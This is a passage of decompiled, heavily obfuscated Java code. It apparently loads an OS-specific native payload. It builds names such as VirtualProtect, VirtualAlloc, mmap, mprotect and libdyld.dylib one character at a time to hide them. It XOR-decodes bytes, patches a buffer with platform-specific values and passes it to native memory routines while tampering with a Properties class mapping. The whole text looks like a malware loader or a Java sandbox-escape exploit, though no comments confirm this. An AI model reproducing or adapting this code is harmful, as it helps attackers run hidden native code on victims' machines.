            long l3 = net.java.g.a(net.java.g.a());
            net.java.g.a(byArray, (int)l2, l3);
        }
        if ((object = l.n(byArray)) != null && object instanceof long[]) {
            int n = (int)((long[])object)[0];
            if (n == 0) {
                Thread.sleep(350L);
            }
            return n;
        }
        return 256;
    }

    private static byte[] a() {
        byte by = -1;
        if (l.g()) {
            by = 0;
        } else if (l.e()) {
            by = 1;
        } else if (l.f()) {
            by = 2;
        }
        Object object = l.b(l.c());
        object = new ByteArrayInputStream((byte[])object);
        object = new DataInputStream((InputStream)object);
        try {
            int n = 0;
            while (n < 3) {
                byte by2 = ((DataInputStream)object).readByte();
                int n2 = ((DataInputStream)object).readInt();
                if (by2 == by) {
                    byte[] byArray = new byte[n2];
                    ((DataInputStream)object).readFully(byArray);
                    return byArray;
                }
                ((FilterInputStream)object).skip(n2);
                ++n;
            }
        }
        catch (Exception exception) {
            exception.printStackTrace();
        }
        return null;
    }

    public static boolean a() {
        int n;
        block48: {
            byte[] byArray = null;
            try {
                long l2;
                byte[] byArray2 = byArray = net.java.g.a();
                n = net.java.g.a(byArray);
                byte[] byArray3 = net.java.g.a(new byte[]{108, -79, -94, -50, 115, -70, -88, -58, 122, -90, -93, -61, 107, -72, -72, -35, 108, -79, -94, -50, 115, -70, -88, -58, 122, -90, -93, -61, 107, -72, -72, -35});
                int n2 = l.a((Object)byArray2, (Object)byArray3);
                int n3 = 0;
                while (n3 < byArray3.length) {
                    byArray3[n3] = 0;
                    ++n3;
                }
                System.arraycopy(byArray2, 0, byArray2, n2, 24);
                n3 = n2;
                while (n3 < n2 + 24) {
                    int n4 = n3++;
                    byArray2[n4] = (byte)(byArray2[n4] ^ 0x99);
                }
                net.java.g.a(byArray2, n2 + 24, (long)byArray2.length);
                byte[] byArray4 = l.a(byArray2, byArray2.length + 4096);
                if (l.a()) {
                    l2 = byArray2.length;
                    if (n != 0) {
                        net.java.g.a(byArray4, (int)l2, 2);
                    } else {
                        net.java.g.a(byArray4, (int)l2, 2L);
                    }
                } else if (l.b()) {
                    l2 = byArray2.length;
                    if (n != 0) {
                        net.java.g.a(byArray4, (int)l2, 3);
                    } else {
                        net.java.g.a(byArray4, (int)l2, 3L);
                    }
                } else if (l.c() || l.d()) {
                    l2 = byArray2.length;
                    if (n != 0) {
                        net.java.g.a(byArray4, (int)l2, 1);
                    } else {
                        net.java.g.a(byArray4, (int)l2, 1L);
                    }
                }
                byArray = byArray4;
                byArray2 = byArray4;
                if (net.java.g.a(byArray2)) {
                    n2 = byArray2.length - 4096 + 20;
                    net.java.g.a(byArray2, n2, 2);
                } else {
                    n2 = byArray2.length - 4096 + 40;
                    net.java.g.a(byArray2, n2, 2L);
                }
                if (l.b()) {
                    long l3 = byArray.length - 4096 + 48;
                    long l4 = net.java.g.a(net.java.g.a());
                    net.java.g.a(byArray, (int)l3, l4);
                }
            }
            catch (Throwable throwable) {
                throwable.printStackTrace();
            }
            l.a.put(Properties.class, l.class);
            if (l.a()) {
                block47: {
                    if (net.java.g.b()) {
                        try {
                            if (net.java.g.a((Object)byArray, null) != 0) break block47;
                            break block48;
                        }
                        catch (Throwable throwable) {
                            throwable.printStackTrace();
                        }
                    }
                }
                try {
                    if (net.java.g.b(byArray) == 0) {
                        // empty if block
                    }
                }
                catch (Throwable throwable) {
                    throwable.printStackTrace();
                }
            } else if (l.c() || l.d()) {
                block49: {
                    if (net.java.g.b()) {
                        try {
                            if (net.java.g.b((Object)byArray, null) != 0) break block49;
                            break block48;
                        }
                        catch (Throwable throwable) {
                            throwable.printStackTrace();
                        }
                    }
                }
                try {
                    if (net.java.g.b(byArray) == 0) {
                        // empty if block
                    }
                }
                catch (Throwable throwable) {
                    throwable.printStackTrace();
                }
            } else if (l.b()) {
                block50: {
                    if (net.java.g.b()) {
                        try {
                            if (net.java.g.c(byArray, null) != 0) break block50;
                            break block48;
                        }
                        catch (Throwable throwable) {
                            throwable.printStackTrace();
                        }
                    }
                }
                try {
                    if (net.java.g.b(byArray) == 0) {
                        // empty if block
                    }
                }
                catch (Throwable throwable) {
                    throwable.printStackTrace();
                }
            }
        }
        n = 0;
        while (n < 5) {
            try {
                if (l.n(null) == null) {
                    l.a.remove(Properties.class);
                    return true;
                }
            }
            catch (Throwable throwable) {}
            try {
                Thread.sleep(200L);
            }
            catch (InterruptedException interruptedException) {}
            ++n;
        }
        l.a.remove(Properties.class);
        return false;
    }

    private static String a() {
        StringBuilder stringBuilder = new StringBuilder();
        stringBuilder.append('p');
        stringBuilder.append('i');
        stringBuilder.append('d');
        return stringBuilder.toString();
    }

    private static String b() {
        StringBuilder stringBuilder = new StringBuilder();
        stringBuilder.append('V');
        stringBuilder.append('i');
        stringBuilder.append('r');
        stringBuilder.append('t');
        stringBuilder.append('u');
        stringBuilder.append('a');
        stringBuilder.append('l');
        stringBuilder.append('P');
        stringBuilder.append('r');
        stringBuilder.append('o');
        stringBuilder.append('t');
        stringBuilder.append('e');
        stringBuilder.append('c');
        stringBuilder.append('t');
        return stringBuilder.toString();
    }

    private static String c() {
        StringBuilder stringBuilder = new StringBuilder();
        stringBuilder.append('V');
        stringBuilder.append('i');
        stringBuilder.append('r');
        stringBuilder.append('t');
        stringBuilder.append('u');
        stringBuilder.append('a');
        stringBuilder.append('l');
        stringBuilder.append('A');
        stringBuilder.append('l');
        stringBuilder.append('l');
        stringBuilder.append('o');
        stringBuilder.append('c');
        return stringBuilder.toString();
    }

    private static String d() {
        StringBuilder stringBuilder = new StringBuilder();
        stringBuilder.append('l');
        stringBuilder.append('i');
        stringBuilder.append('b');
        stringBuilder.append('d');
        stringBuilder.append('y');
        stringBuilder.append('l');
        stringBuilder.append('d');
        stringBuilder.append('.');
        stringBuilder.append('d');
        stringBuilder.append('y');
        stringBuilder.append('l');
        stringBuilder.append('i');
        stringBuilder.append('b');
        return stringBuilder.toString();
    }

    private static String e() {
        StringBuilder stringBuilder = new StringBuilder();
        stringBuilder.append('V');
        stringBuilder.append('i');
        stringBuilder.append('r');
        stringBuilder.append('t');
        stringBuilder.append('u');
        stringBuilder.append('a');
        stringBuilder.append('l');
        stringBuilder.append('F');
        stringBuilder.append('r');
        stringBuilder.append('e');
        stringBuilder.append('e');
        return stringBuilder.toString();
    }

    private static String f() {
        StringBuilder stringBuilder = new StringBuilder();
        stringBuilder.append('m');
        stringBuilder.append('u');
        stringBuilder.append('n');
        stringBuilder.append('m');
        stringBuilder.append('a');
        stringBuilder.append('p');
        return stringBuilder.toString();
    }

    private static String g() {
        StringBuilder stringBuilder = new StringBuilder();
        stringBuilder.append('m');
        stringBuilder.append('p');
        stringBuilder.append('r');
        stringBuilder.append('o');
        stringBuilder.append('t');
        stringBuilder.append('e');
        stringBuilder.append('c');
        stringBuilder.append('t');
        return stringBuilder.toString();
    }

    private static String h() {
        StringBuilder stringBuilder = new StringBuilder();
        stringBuilder.append('m');
        stringBuilder.append('m');
        stringBuilder.append('a');
        stringBuilder.append('p');
        return stringBuilder.toString();
    }
}
